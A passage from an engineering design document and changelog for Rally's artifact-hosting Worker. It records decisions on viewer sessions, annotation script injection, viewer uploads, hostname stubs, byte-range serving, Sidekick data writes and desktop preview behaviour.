compromise of the serving Worker exposes artifact content, viewer sessions, and
the ability to submit work to explicitly bound Sidekicks. Their runs retain
normal Sidekick authority.

`viewer_sessions` is also readable and writable by an admitted operator through
the engineering MCP. It stores digests rather than cookie values, so nothing
there reconstructs a live session, but an operator who can write the table can
mint one; that is inside that console's stated authority rather than a boundary
this module holds, and [`engineering-mcp.md`](engineering-mcp.md) owns it.

### Annotation picking

A Rally viewer's HTML responses carry Rally's annotation script, prepended as
the first child of `<head>` in `serveCurrent`, with `defer` so the page parses
without waiting on it: a string edit on a static asset (skipping any `<head>`
inside a comment), an `HTMLRewriter` on an active site's streamed response, in
the same places the social preview is injected. The rule in `annotation-script.ts` is
a valid viewer session (the desktop's view and pop-out, or a person who opened
the site from Rally in their own browser, where it is inert) or a framed
request when `BROWSER_APP_ORIGIN` is configured (the browser client, whose
frame Safari views without the partitioned cookie), and only for a navigation:
a page's own `fetch()` of a partial carries the same cookie and gets its bytes
as published. A public read, a crawler and an unfurler get the page as
published. The file itself is served at
`/__rally/picker-<hash>.js` before the hostname lookup, like the bootstrap,
and cached for a year only when the hash is the serving isolate's own; another
build's path is answered but not cached, so a deploy cannot leave a browser
holding the old script under the new name. The desktop calls the script's API
through `executeJavaScript` and captures the selected element as a PNG crop;
the browser client posts to the frame. Prior-version mounts carry no script:
a saved spot reopens through the authorized
`GET /resources/:id/versions/:version/site-preview` route, which serves frozen
HTML assets without running old site code, and a missing or mismatched element
shows its saved quote and image. The script and trust boundaries are owned by
[artifact annotations](artifact-annotations.md).

## Changelog

### 2026-12-02 — A stateful site takes viewer uploads, sends them to Sidekicks, and lists them for takedown

**What changed:** A `SiteData` that defines `onUpload` opts its site into
`POST /__rally/files` (manifest `uploads: true`). The supervisor stores the file
as an artifact-owned Workspace draft, calls the hook once in the facet, and
keeps, indexes and optionally serves the file, or deletes it. Kept files answer
at `/__rally/files/<id>/<name>` when served, and through `env.FILES` in the
site's code. `ArtifactHostDO` migration 5 adds `uploaded_files`; WorkspaceDO
gains `createArtifactUpload`, `keepArtifactUpload` and `deleteArtifactUpload`.
`send({ files })` hands uploads, kept or draft, to a Sidekick run ([Automation lifecycle](automation-lifecycle.md)).
Editors see every upload in the Stored data menu's Uploaded files list
(`GET`/`DELETE /resources/:id/artifact/files`), with whether it is shown and
which runs it was sent to, and can delete one after confirming; the list is
left out for a site whose live version takes no uploads and holds none. The
browser frame sandbox,
now `ARTIFACT_FRAME_SANDBOX` in `@rally/contracts`, gained `allow-downloads`
and `allow-storage-access-by-user-activation`, and iOS saves a site's file
through the share sheet ([Mobile canvas client](mobile-canvas-client.md)).
`publish_resource` reports `uploads`, and `building-live-sites` teaches the
endpoint, with examples in its `reference/viewer-uploads.md`.

**Why:** People ask for sites that take files, mostly to hand to a Sidekick,
and site code had no way to keep one: `ASSETS` is read-only, SQLite caps a blob
at 2 MB, and `connect-src 'self'` rules out a presigned upload. Rally taking the
upload keeps bytes out of model code; the hook keeps the decision with the
site. The upload runs in the supervisor rather than the serving Worker because
the Workspace row, the staged-object ledger and the facet are all there. The
row is a Workspace resource because most uploads go to a Sidekick run, which
attaches resources; the host index is what keeps "no cross-DO call while
serving" true for a shown file. Rejected: host-only storage (a copy at every
send), every site accepting uploads, and presigned URLs. The PRD planned
`sandbox` on every file response; a PDF goes without it because Chromium's
viewer will not show a sandboxed document, and non-inline types are sent as
`application/octet-stream` so the annotation and social-preview rewriting
cannot treat an uploaded HTML file as a page.

**What to respect:** The served flag, not the random id, protects an unserved
file; never serve an index entry without checking it. Every by-id path reads
the artifact's own index, and every WorkspaceDO call names the artifact, so an
id never crosses artifacts. Do not widen the inline allowlist to a type that can
run script (SVG, HTML, any `+xml`). A file sent to a run stays while the run
holds it, even after an editor deletes it from the site: deleting removes the
index entry, so the site loses it at once, but not the run's copy. The frame
gets no popup tokens; see
[Canvas artifact access](canvas-artifact-access.md#framed-sites-in-safari).

### 2026-12-02 — New hostname stubs are random alphanumeric characters

**What changed:** `ensureArtifactHostname` reserves eight random lowercase
consonants and digits instead of a four-word stub from
`lib/friendly-identifier.ts`, and the host label appends the region suffix with
no hyphen: `k3x9q2mzg.rallyusercontent.com`. Platform migration 0004 and
WorkspaceDO migration 157 widen the stub shape checks to admit both forms, and
`ArtifactHostnameStubSchema` and `parseArtifactHost` read both. A region's
`artifactSuffix` must now be one character.

**Why:** The team asked for short alphanumeric addresses over generated words.
The draw no longer needs an HMAC key or the workspace id: `UNIQUE (region,
artifact_id)` on the route table already makes concurrent callers for one
artifact converge on one row, which the deterministic attempt sequence used to
guarantee, and a stub another artifact holds simply triggers a fresh draw.
The alphabet leaves out vowels so a public address cannot spell a word; the
parser and database checks still admit any letter, so that choice can change
without a migration.

**What to respect:** Four-word stubs already issued are permanent origins and
must keep their hyphenated label, parsing and serving; never narrow the shape
checks back to one form. The region suffix is always the label's last
character, which is what lets the stub grow: the schema and both database
checks already admit 8 to 62 characters, so a longer stub is a change to
`STUB_LENGTH` alone. 31^8 stubs make collisions rare, but the
allocation-attempt limit is still open and the team's to set.

Desktop and mobile builds bundle `parseArtifactHost`, and builds that predate
this change cannot read a random stub: until they update, new artifacts do not
preview or pop out on desktop, and site cookie renewal fails on mobile. The
team chose to ship the reader and the allocator together and accept that.
For the same reason, rolling the Worker back past this change breaks every
random stub issued in between. A future change of address shape should ship
the reader to clients first and switch the allocator after.

### 2026-11-16 — The facet's loader callback reads its module on every run

**What changed:** `facetFor` hands the Worker Loader `facetWorkerCode`, a
callback that fetches the server module from R2 and reads it each time it
runs. Before, `facetFor` fetched the R2 object in the outer `facets.get`
callback and read its body inside the inner `loader.get` callback.

**Why:** The loader documents that its callback "could run any number of
times": it runs again whenever the runtime starts a fresh isolate for the same
id, behind a stub it already handed out. The second run read a spent body and
threw `Body has already been used`, so every stateful site answered 500 to
whatever request came first after an idle gap of a few seconds. On a podcast
site that was the `<audio>` range probe (the player gave up, in the desktop and
mobile apps alike), Apple Podcasts' first fetch of the feed (it refused to add
the show) and every other poll of the page's API. The stateless path already
read its module inside the callback and was not affected.

**Considered and rejected:** Reading the body once to a string outside the
callback. It works, but keeps the source in the supervisor's memory for as long
as the facet stub lives, and leaves the next edit to this function one step from
the same bug. A runtime retry on `Body has already been used`, which hides the
cause.

**Consequences:** Everything a loader callback returns is read inside it.

### 2026-11-16 — Site files are stored once by digest; stored bytes revalidate; files answer at their own name

**What changed:** A site version is its manifest (`assetStore: "blobs"`): each
file is stored once at `artifact/<id>/blobs/<sha256>` and shared by every
version that holds it, and every reader resolves keys through
`manifestAssetKey`. A republish writes only bytes the live version lacks,
streamed from the sandbox, under two budgets: 25 MB read whole (memory) and
`MAXIMUM_STREAMED_PUBLISH_BYTES` streamed (transfer, the team's to raise).
Stored files and static assets are `private, no-cache` and answer
`If-None-Match` with `304`; a published file is also served at `/<its name>`.

**Why:** A feed's episodes have to live in its own site, because a site page
plays only its own origin's media. Each version used to own a full copy of
every file, so every republish re-read and re-counted the whole site, and one or
two episodes filled it. Podcast apps re-downloaded unchanged files on every
refresh, and some read a file's type from a URL that ended in `/`.

**Considered and rejected:** Copying unchanged files between version prefixes
(an earlier draft of this change), which still cost a full-site copy per episode. A patch
publish, which the team declined so the model keeps one whole-directory call.
Workspace-wide blobs, which let one artifact probe another's files. Edge
caching, which keeps serving after a Canvas goes private.

**Consequences:** A file counts as stored, unwritten and unbudgeted, only
when blobs are on and the live version holds it as this artifact's blob; with
blobs off every file streams and counts, as before. Blob writes are behind `ARTIFACT_BLOB_STORE=on`, off in this
release: the serving Worker is promoted after the API, and the release before
cannot parse a manifest with `assetStore`, so the readers ship one deploy before
the writer. Once it is on, rolling back past this release breaks every site
published since. A file the live version holds but not as this artifact's blob
streams from the sandbox rather than being copied R2 to R2, which would need two
connections per upload lane. Pruning versions must keep every blob a kept manifest names,
with a grace window for a publish in flight. A directory missing a file removes
it, so agents import a site before adding to it in a new sandbox, and import
still reads and writes every file one at a time through the Worker: adding one
episode in a fresh sandbox moves the whole back catalogue, which is the next
limit on a show's size. Revalidation still goes through admission, so it saves
bandwidth, not reads.

Shipped in #1626.

### 2026-11-15 — Stored files and assets answer byte ranges

**What changed:** Published files, static assets and `env.ASSETS` reads go
through one helper that honours a single byte range (`206`, `416`), and sends
`Accept-Ranges`, `Content-Length` and `ETag` on every response. A `HEAD` reads
metadata only. The site content-type table gained `rss`, `atom`, `ics` and
`m4a`.

**Why:** A podcast feed's audio could not be seeked: every response was the
whole object with `200`, so a player could not skip ahead until an episode had
downloaded, and Apple's podcast directory refuses media that does not answer
ranges. Assets also sent no length. A `HEAD` read the whole object to throw it
away.

**Considered and rejected:** Multipart responses for several ranges, which no
player needs; RFC 9110 lets the whole object answer instead. Handing the
`Range` header straight to R2, which leaves a range past the end to R2's own
error rather than a `416`; a ranged request reads metadata first instead, one
extra read only when a range is asked for. Relaxing `private, no-store` for
public reads, which is a separate decision: a shared cache cannot tell an
anonymous response from a personalized one.

**Consequences:** A new path that serves stored bytes uses
`storedObjectResponse` rather than `PAYLOADS.get`, or it loses ranges again.
A path that rewrites a response after it is served strips the stored body's
headers (`withoutStoredBodyHeaders`): `HTMLRewriter` keeps them, and review
found that the new `Content-Length` would have truncated every active-site page
Rally injects into.
Each stored key is one immutable version, so a range never splices versions.

### 2026-11-15 — Viewer sessions last a year from the last open

**What changed:** `VIEWER_SESSION_LIFETIME_MS` is one year, and `admitRequest`
renews it when the serving Worker reports an open: a `top_level` fetch-metadata
verdict that also carries `Sec-Fetch-Site: none` (an address bar or an app's
WebView) or `Sec-Fetch-User: ?1` (a click). A page's own fetches, reloads and
scripted navigations produce neither.
The Worker re-sets the cookie with the renewed `Max-Age`.

**Why:** The mobile app keeps pinned artifacts loaded and opens them on their
cookie. A fixed day meant every pinned tab expired overnight and the morning's
first tap paid a visible trip through the app's API for fresh access. The team
chose the year (2026-11-15).

**Considered and rejected:** Renewing on any request: an abandoned page would
poll forever, deleting the sleep guarantee. Keeping 24 hours and renewing in the
app in the background: kept the cap, but the team preferred fewer moving parts.

**Consequences:** The guarantee's bound is now a year after the last open, not a
day after mint. A page cannot renew itself by bouncing through an outside
redirect on a timer, since that navigation has no user activation; review found
that a `top_level` verdict alone would have allowed it. Revocation
still ends a session at once through membership incarnations, but a
resource-scope change that publishes no artifact-session revocation (see the
2026-09-21 entry below) no longer lapses within a day: it
holds for as long as the person keeps opening the page. Any such change that
must cut access has to publish a revocation. Reverting this change does not
shorten sessions minted while it was live: their rows keep an `expires_at` up
to a year out, so a rollback also needs a one-off clamp of `expires_at` in
every artifact host. Each mint also prunes open codes nobody redeemed once the
code itself expires, since their rows now carry the year-long expiry.

### 2026-11-14 — Sites of connected data stay live and offer a Sidekick

**What changed:** `building-live-sites` gained "Keep data from connected
accounts live", described under **Sites built from structured data**. The
source key must be declared unique at build time, because `write_artifact_data`
refuses schema changes and an upsert needs the constraint. Seed rows are
written once after publishing, from the Chat, never in `SiteData`'s setup,
which runs on every start and would undo newer writes. A row-writing
refresh needs no shared-output claim and succeeds when its writes do. The
"ship data as files" and "no network" steps now limit a data file to data that
will not change.
`creating-an-app` points app requests built from connected data at that
section, and `reporting-on-data` builds a reactive site for anything the person
will keep using as the data changes, not only when they ask for a refresh.

**Why:** A request for "a micro-CRM of who Alex and I have talked to about
piloting Rally" was built with its contacts baked into a seed file and no
Sidekick. The skills never suggested one: `reporting-on-data` allowed a reactive
site only when asked, and `building-live-sites` taught that outside data is
fetched once and published as a file. The person expected a CRM that updates
itself from both accounts.

**Consequences:** The offer is a question, not a default action, unless the
request already asks for updates; a Sidekick run skips it. A trigger on another
person's account still needs that person to connect it and approve it as a
source. The Canvas agent's handoff cannot send that request (`asksForSources`
refuses agent-started turns), so the person asks the wizard themselves.
Overlapping runs can finish out of order, so refreshes only move a row
forward: dates merge with `MAX` and other source facts change only when a
newer `source_updated_at` arrives.

### 2026-11-12 — Public sites accept anonymous writes by default

**What changed:** `building-live-sites` and `creating-an-app` now teach that an
anonymous visitor on a public site may add, edit, delete and clear like anyone
else. The viewer-header check moved from a guard in front of every write to the
one route that needs identity, the RSVP example says why it is the exception, a
new anti-pattern names the blanket guard, and the page's 401 handling shows the
handler's own text rather than "session ended".

**Why:** A public grocery list built in production refused "Clear all" from a
signed-out visitor with "Your session is unavailable". Rally had admitted the
request; the site's own code answered 401 because the skill's only example of a
write began with that guard, and `creating-an-app` said people sign in to add
entries unless the request named outsiders. Product decided a public site's
writes are open by default.

**Consequences:** Anyone with a public site's link can change or delete its
shared data. That is the intended default; a site that must not allow it asks
for identity on that route or narrows the audience.

### 2026-11-12 — A Sidekick's wizard can check the row write it saves

**What changed:** `artifactDataWriteAccess` offers `write_artifact_data` to a
Sidekick's wizard as `sidekick_wizard`, gated like a Sidekick run (the site's
Canvas attached to the Sidekick and open) and, like a run a person asked for,
only as a person who can open that Canvas. The wizard's Canvas guide tells it
to test a saved write on a row it can tell is a test, read it back, delete
what the test added, restore what it changed and confirm none is left, so the person's first
look at the app shows only their own data.

**Why:** In a production Canvas, a grocery list's sorting Sidekick was
activated with its write untested. The wizard could check its SQL only
against a local copy, said live writes were untested, and the Canvas agent
passed that on to the user. The 2026-11-10 entry that kept the wizard out
rejected it because read access is granted widely. This gate does not use
read access: it is the attachment rule a run already passes.

**Considered and rejected:** A tool that sends one test input through the
app's invocation path. It would also prove the trigger binding, but it is a new
tool and its run's row is just as real. Leaving the wizard out, which ships
each app Sidekick unchecked.

**Consequences:** A wizard test writes the person's real data. Only the guide
asks the wizard to remove the row: nothing enforces it.

### 2026-11-11 — Active apps invoke their dedicated Sidekicks

Apps such as shopping trackers need semantic processing after a submission,
with the Sidekick writing through its standard artifact tools. Added a named,
app-scoped invocation capability for both active runtimes, backed by accepted
Sidekick triggers and existing occurrence admission. One app can bind many
Sidekicks; each Sidekick binds one app. Admission is synchronous RPC because
the route needs the committed run ID; execution remains asynchronous through
the existing alarm and provisioning Queue. General artifact networking and
new execution policies were rejected: app invocations retain normal Sidekick
authority. Additional viewer privacy and write-deduplication mechanisms were
explicitly deferred. Future changes must preserve host-derived app identity
and avoid waiting for a run while holding its artifact facet request. Site
publication exposes its canonical artifact ID so authoring can bind the app
without deriving an ID from its public hostname or confusing it with the
resource ID; the live authoring walkthrough exposed that missing output.

### 2026-11-11 — Separate artifact use from Canvas editing

**What changed:** Published websites and files now inherit the Canvas’s artifact audience. The serving host authorizes each request from a local versioned snapshot; public access is explicit. This replaces the earlier public-by-default fallback and session-as-permission model. Routing remains unchanged. See [Canvas artifact access](canvas-artifact-access.md).

**Why:** Artifact audiences can be broader than editors. Queue-delivered local
checks preserve low-latency serving without per-request cross-DO or D1
authorization calls, accepting propagation delay.

### 2026-11-10 — One function holds the order of a site publish

**What changed:** `publishSiteVersion` and `activateSiteVersion` in
`services/terminal/site-resource-bridge.ts` now run the steps of a site
publish: claim, files and manifest, hostname, the caller's resource row,
registry, pointer. Rally's publish, a person's and a Canvas seed's each call
it and pass only their own row write as `recordResource`.

**Why:** Seeding the Getting Started guide added a third publisher, and review
of it pointed out that the order, which this document calls the contract, was
then written out by hand in three places. A change to it would have had to be
made three times and nothing would have failed if one was missed. It was
folded in the same pull request at the owner's direction.

**What a future change has to respect:** the three publishers differ in their
row write and in what a lost race means, and that stays theirs:
`recordResource` answers `false` to stop activation, or throws. A fourth
publisher supplies its own, and does not sequence the steps itself. The
lower-level writes stay exported for tests and for the engineering
inspection, not for a new caller to order by hand.

### 2026-11-10 — A run can write a stateful site's rows

**What changed:** A fourth data tool, `write_artifact_data`, runs one INSERT,
UPDATE, DELETE or REPLACE against a stateful site's database
(`ArtifactHostDO.writeData`, the facet host's `rallyWrite`). It is offered to
a Canvas's Chat, for sites its own Canvas holds, and to a Sidekick run, for
sites whose Canvas is attached to that Sidekick and still admits the person
the run acts as
(`sidekick_conversation_attachments`, answered by WorkspaceDO's
`artifactDataWriteFacts`). The site's own code already writes its database
from viewer traffic; that path is unchanged.

**Why:** A Sidekick that keeps a site current (a row per new email) could
only import the site, edit it and publish it again. Recurring runs overlap
and nothing coalesces them, so two runs importing the same version lost one
another's update, and every event minted a site version and a notification to
everyone who pinned the site. A row write is one atomic statement and makes
no version.

**Considered and rejected:** Republishing per event, for the lost updates and
the version and notification per event above. Offering the tool to a
Sidekick's wizard conversation or to any run that can read the site: reading
is granted widely (a Sidekick reads any site its run-as person can), and
writing someone's poll should take the Canvas being attached to the Sidekick.
A write that can change the schema: the site's code is written against its
own tables, and a run that altered them would break a page that no publish
had touched.

**Consequences:** `writeData` does not know who is calling, so any new caller
must gate first, as `resolveWritableArtifact` does. The Sidekick gate reads
only `sidekick_conversation_attachments`; a Canvas a Sidekick writes
(`canvas_directory.writer_sidekick_id`) admits its runs only through a row in
that table. A member who is not the site's author cannot write from a Chat
on a site with private rows. The tool is `record_before_execute`, so an
interrupted write is reported as ambiguous instead of being run again, and
the description asks the model for idempotent statements. `rowsWritten` is a
physical counter; a caller that needs to know which rows changed uses
`RETURNING`. A SQL failure in `query_artifact_data` still throws untyped from
the facet; only the write path returns it as `sql_error`. Rows a run wrote
are as untrusted as rows a visitor wrote.

### 2026-11-09 — Retain Canvas archive authority at the serving boundary

An admitted artifact session otherwise lasts until expiry even after its Canvas
closes. Queue-only Chat revocation cannot reach it. Archive uses the existing
durable alarm store to withdraw each artifact and leaves a local tombstone, rather
than polling parent authorization on every asset read. Delayed publishers and
open-code minting must not recreate the withdrawn authenticated access.

### 2026-11-09 — A site version is claimed before it is written, and serving never moves back

**What changed:** A site publish claims its next version with a create-once R2
object (`claimArtifactVersion`, `artifact/<id>/v<n>/claim`, `If-None-Match: *`)
before any of its files are written, moving to the next number if the claim
is taken. `registerArtifact` and `ArtifactHostDO.recordPublish` refuse a lower
version than the one they hold (an upsert fenced on `current_version`, its
returned row the witness) and say whether they moved.

**Why:** A person's publish into a Canvas (`docs/rally-mcp.md#publishing`)
made concurrent publishes of one name possible from outside a run: both read
the same version, wrote the same R2 keys, mixed each other's files, and the
loser of the resource row's swap still pointed the host at its manifest. A
retry finishing a half-done publish could also move serving back over a newer
one. A reservation column in `artifact_registry` was rejected because it needs
a migration; conditional puts on every asset were rejected because they cannot
tell a call's own retried upload from a rival's. Version numbers may now have
gaps where a claim's publish failed; nothing reads them as contiguous. Rally's
own terminal publish (`publishSiteResource`) claims the same way, and its
loser answers `resource_publish_conflict` rather than activating.

### 2026-11-03 — Per-viewer rows, sign-in from a site's link, public submissions

**What changed:** A table with a `private_to_viewer` column is private: the
Data view, CSV export and agent data tools show a member who is not the
site's author only their own rows. `ArtifactHostDO`'s read methods take a
required `ArtifactRowScope`. A page-load 401 now redirects to sign-in, and
any request without a session reaches the handler with no identity.

**Why:** A personal journal site was private on the page and readable by
every member one click away. A protected site's link was a dead end for
anyone who did not open it from inside Rally. And sites could not take
submissions from the public, which polls and forms need.

**Considered and rejected:** Naming the column `viewer_id`, which invites
copying it from the header and making shared lists private. Rewriting a
member's free SQL onto filtered copies of private tables: it worked, but each
new SQLite spelling (quoted names, non-ASCII, generated columns, FTS5 tables,
Unicode spaces) was another leak to patch, so members page private tables
instead. Hiding only the search indexes whose SQL names a private table: an
index fed by a trigger, a view or another index leaked, so on a site with a
private table every virtual table reads as empty to a member.
A per-site opt-in for public submissions, removed as friction for the model.

**Consequences:** Sites published before this change were written while
Rally refused anonymous unsafe requests, so any that never check for a
viewer now accept anonymous writes from any origin; that cannot be undone for
data already written. `private_to_viewer` does not hide rows from Sidekick or
Organization-principal runs, or from a member typing into a Sidekick run,
who reads as themselves. The column name is the contract, shared from
`@rally/contracts`. Anyone adding a read path must pass a scope, which the
required parameter enforces, and an unknown scope narrows. Loader ids now
carry a fingerprint of Rally's own isolate code, so a deploy that changes it
cold-starts each site's isolate once. A page-load redirect to sign-in is
withheld when the session check itself failed, so a broken check cannot loop
a person through sign-in. The desktop artifact view refuses that redirect,
since it leaves the artifact origin; a desktop viewer whose session expired
reopens the site from Rally.

### 2026-10-29 — The serving Worker gives Rally viewers the annotation script

**What changed:** `serveCurrent` prepends `<script src="/__rally/picker-<hash>.js">`
to successful HTML for a request with a valid viewer session or a framed
browser-client load, and the Worker serves that file before the hostname
lookup. Static assets are rewritten as text and active responses through
`HTMLRewriter`, next to the social-preview injection.

**Why:** The desktop and the browser client both needed Rally's picker inside
the artifact's document. The browser's frame is another origin, which the app
cannot reach; the desktop could, through an isolated world, and retiring that
was a choice for one transport over two. The
2026-10-19 design had refused injection for the forgery it allows; the
requester judged that not a real threat for agent-authored pages.

**Considered and rejected:** Injecting on a pick flag with a reload (loses page
state and ends on navigation); injecting for every response (puts Rally code
in public pages for no reader); keying only on the viewer session (excludes
Safari's cookieless frame).

**Consequences:** Public responses must stay byte-identical, which the hostname
tests pin. The script path is reserved under `/__rally/`, and the artifact CSP's
`script-src 'self'` is what admits it; a page's own `<meta>` policy cannot
refuse a script that precedes it, which is why it goes first in `<head>`. The
`building-live-sites` skill gained a "Recreating a person's view" step: a
browser-client comment carries the viewer's window instead of a screenshot,
and the agent rebuilds that window in its sandbox with the Playwright already
in the snapshot before a visual edit.

### 2026-10-22 — Preserve raw source data before building a site

**What changed:** The site skill loads `using-external-structured-data` for
raw-response transfer, source-row preservation and field-by-field validation in
initial builds and refreshes. The general procedure lives in that shared skill;
the site skill retains the site's data format and publication requirements.

**Why:** A calendar builder read complete Sheet values but manually reconstructed
37 posts, dropping populated copy and altering other fields while passing a
row-count assertion. Repeating the existing instruction to transform with code
would not explain how the returned records reach that code or what to validate.

**Consequences:** Agents must fix known field loss before publication. The
procedure does not claim a direct connector-to-file tool exists or that comparing
against copied inputs proves the copying was lossless.

Pull request: [#1421](https://github.com/juno-ai-labs/avalon/pull/1421).

### 2026-10-21 — Site refresh guidance preserves the publication conversation

**What changed:** The site skill requires both the original publishing
conversation and directory path, and explains Terminal activation and source
recovery for later runs.

**Why:** Path-only refresh instructions promised the existing URL even for
personal or workspace Sidekicks, whose publication namespace differs from the
thread that created the site. Following that guidance would create a second site.

**Considered and rejected:** Assuming a source import redirects publication;
it copies the files but leaves the run's publication target unchanged.

**Consequences:** A thread's refresh Sidekick must be owned by that thread.
Runs that cannot target the original conversation report the limitation rather
than publishing a replacement under a new identity.

Pull request: [#1394](https://github.com/juno-ai-labs/avalon/pull/1394).

### 2026-10-19 — Stored data lives in the artifact title-menu pop-out

**What changed:** Stateful sites contribute a Stored data menu level through
`DetailHeaderAction.menu`. The table picker, rows and CSV export mount only
when that level opens. The site preview stays mounted; the existing overlay
snapshot and native-view hiding behavior keeps the pop-out above it.

**Why:** Stored data belongs with the artifact's other menu sections. Replacing
the live page required tearing down and reopening a preview just to inspect its
rows, losing the original in-page state. A shared detail-menu primitive lets a
detail supply its own section without moving its data-fetching logic into the
panel host or duplicating it for detached windows.

**Consequences:** Closing the menu or going Back unmounts the table view and
restores the same preview without minting new access. Table selection and CSV
copy keep using the existing data APIs; authorization and row retrieval are
unchanged. Wide tables scroll inside the pop-out.

### 2026-10-18 — An overlay covers the page instead of blanking it

**What changed:** Before the rail preview collapses under a menu or dialog,
the renderer asks the main process for a still of the page
(`snapshotArtifactPreview`, `capturePage` as a JPEG data URL) and shows it in
the pane until the overlay closes and the view is back in place.

**Why:** Opening the artifact's own title menu (Rename, Copy link, Pin,
Versions) blanked the whole site behind it, which reads as the page having
crashed. A native view cannot sit under DOM, so the view still has to go; the
still is what keeps the page in sight. Shrinking the view around the overlay
was rejected: a popover in the middle of the pane leaves no rectangle to
shrink to.

**Consequences:** The still must be taken, and painted in the pane, before
the zero rectangle is sent (decode, `flushSync`, then wait a frame); a
`setState` alone lets the view collapse before React draws it. The renderer holds every update while the capture is in flight so a
mutation burst cannot collapse the view first. The overlay is invisible and
unclickable until that hide goes out, so the wait is bounded: past
`STILL_WAIT_MS` (150 ms, set by the team) the view hides with no still and the
pane is blank, as before. The still is placed at the rectangle the view held,
since a view clipped by the rail captures only its visible slice. The still is
a picture, not the page: nothing under an overlay is interactive, which it was
not before either. No still is taken while the view is still loading behind
"Opening…": the view is hidden then, and there is no site on screen to keep.

### 2026-10-18 — One "Opening…" per open, and no route read before the bootstrap

**What changed:** The rail preview's `WebContentsView` stays hidden
(`setVisible(false)`, at the pane's bounds) until `loadArtifactDocument` sees `dom-ready` on a document that is not
`/__rally/open`; the browser client's frame stays `visibility: hidden` until
its first `load`. The rail's "Opening…" now lasts until the preview reports it
is showing, rather than until access is minted. The serving Worker answers
`/__rally/open` before the D1 hostname-route read.

**Why:** Opening a site showed two loading looks in turn: Rally's own
"Opening…" in the pane, then the bootstrap's "Opening… One moment." in
system type on a `Canvas` background, painted over it by the view. The
bootstrap needed nothing from the route read, so every open paid a D1 round
trip before its first step, and the path told a known host from an unknown one
by 200 against 404.

**Considered and rejected:** Having Electron `POST` the code to the redeem
endpoint itself, skipping the bootstrap and one more round trip. That request
carries `Sec-Fetch-Site: none`, which the redeem fence refuses; widening the
fence is a security change and was not worth it for this. Making the bootstrap
page blank: the system browser and the pop-out still show it, and there it is
the only loading look.

**Consequences:** A site whose document never reaches `dom-ready` keeps the
rail on "Opening…" rather than showing a half-loaded page. The frame relies on
Chromium firing no `load` for the bootstrap, whose form `POST` replaces it
mid-parse; a check in a real Chromium confirmed it. Safari and Firefox were not
checked: where a browser does fire one, the frame shows the bootstrap for one
round trip, as before. The frame's `load` also waits for the site's images, so a
site with a slow image stays behind "Opening…" until they finish; a cross-origin
frame gives the parent no earlier signal without Rally script inside the site.
The view is hidden with `setVisible`, never by collapsing it to a zero
rectangle: the site's startup scripts run before `dom-ready`, and a 0×0
viewport left a canvas or chart sized once at load empty.

### 2026-10-15 — The skill checks layout by looking, and names the grid trap

**What changed:** The `building-live-sites` skill tells the model to write
the base stylesheet for a 400px viewport with `min-width` queries, to
screenshot the site at 400px and 1280px and look at it before announcing, and
names the hidden-grid-item trap. The panel's resize target and the even split
it opens at are recorded in [`desktop-layout.md`](desktop-layout.md#changelog).

**Why:** A generated market map rendered one word per line in the panel and
fine in a browser tab. The site's CSS hid its side rail below 900px with
`display: none` but kept `grid-template-columns: 0 1fr`, so the content fell
into the zero-wide column. Nothing in Rally was wrong. The skill already said
"narrow-first"; the model wrote desktop-first anyway and had no way to see the
result.

**Considered and rejected:** Screenshotting in the Worker with Browser
Rendering. It needs the site published first and a browser binding in each
region, where the sandbox already has the files.

**Consequences:** A public active site is checked at its published URL, which
the Trusted-only network baseline reaches through `*.rallyusercontent.com`
(#1246); a protected site gets the local layout check only. The check-and-fix
loop has no pass limit; each pass costs two screenshots and a model turn.

Shipped in [#1248](https://github.com/juno-ai-labs/avalon/pull/1248).

### 2026-10-15 — The rail preview converts CSS pixels through window zoom

**What changed:** The composited `WebContentsView` converts the renderer's
CSS-pixel rectangle through the window zoom factor before `setBounds`. The
embedded browser's `dimensions()` now calls the same `clampBounds` helper.

**Why:** A Rally window whose zoom was not 1 placed the native view short of
the pane: zoomed out, a gap on the left of the rail; zoomed in, overlap into
the transcript. Prompting the generated site did nothing because the page
was already flush in a normal tab.

**Consequences:** Desktop preview bounds must keep using the window zoom;
dropping the factor reintroduces the gap or the overlap.

### 2026-10-13 — A detail's header actions are data the header draws

**What changed:** A reactive site's Stored data, Open in a new window, Copy public
link and Open in browser are now `IconGroupAction`s the detail declares with
`useDetailHeaderActions`, and the panel header puts them in its `IconGroup`
beside Expand. They are round like Close and fold into "⋯" when the header is
crowded or at phone width. `IconGroupAction` gained `pressed`, for the Stored
data toggle (a check on its row once folded). Over a reactive site the header's
labels, "⋯" and Close included, open to the left of their buttons. The rail and
copy button now draw Tabler icons, like the header around them.

**Why:** The product owner flagged the four buttons as not following the
standard icon group, and asked for one icon set and for the "⋯" label to be
visible. They were portaled into the header as finished buttons,
so they kept the old rail's square look and spacing and could not fold.

**Considered and rejected:** Restyling the portaled buttons with CSS that keys
on where the slot sits. It fixed the look but not the fold, because
`IconGroup` can only fold actions it was given as data. For the labels, opening
them upward: at the top of the window Radix flips them back down, which is why
the old buttons' labels were hidden despite asking for `top`. Moving the page
aside while a label shows would make it jump on every hover.

**Consequences:** A detail's actions are limited to what `IconGroupAction`
carries: a label, an icon, a click, disabled and pressed. Which way labels open
is the host's call, set once for the header with `tooltipSide`. Copy
feedback is the label and glyph changing, with the live region rendered by the
detail. A detail must memoise the array it declares, since each new one
re-renders the host.

Shipped in #1219.

### 2026-10-03 — The browser client may frame an artifact

**What changed:** With `BROWSER_APP_ORIGIN` configured, artifact responses
allow that one origin in `frame-ancestors` and drop `X-Frame-Options`, and a
redemption inside a frame sets a partitioned `SameSite=None` viewer cookie. The
browser client, guest and member shells alike, previews reactive artifacts in a
sandboxed iframe.

**Why:** A browser has no main process to composite the preview, and the full
browser client PRD chose an inline preview over opening a tab (decision 6).

**Considered and rejected:** Keeping the new-tab pop-out only. A `frame-ancestors` allowlist of every Rally surface, when only the
browser client frames.

**Consequences:** This reverses, for one origin, the rule that nothing Rally
owns frames an artifact. The desktop still composites. Changing who may frame
an artifact is a change to `allowBrowserFraming` and this document together.

Shipped in #1082. Design: [Full browser client PRD](PRDs/2026-10-03_full-browser-client/prd.md).

### 2026-09-21 — Receipt drift cannot block a live page

**What changed:** ArtifactHostDO no longer needs a one-off compatible receipt.
Like every migrated object, it logs a structured warning when a stored migration
hash differs from the current implementation and continues initialization.

**Why:** The preceding repair restored the known comment-only fingerprint, but
an allowlist still made the next unexpected receipt difference a permanent user
outage. A migration-history diagnostic must not replace a usable live page with
an opaque 500.

**Considered and rejected:** Expanding the ArtifactHostDO hash allowlist as new
differences appear. That responds only after users are already blocked and makes
availability depend on classifying every past edit before deployment.

**Consequences:** The canonical artifact migration hashes stay pinned, and hash
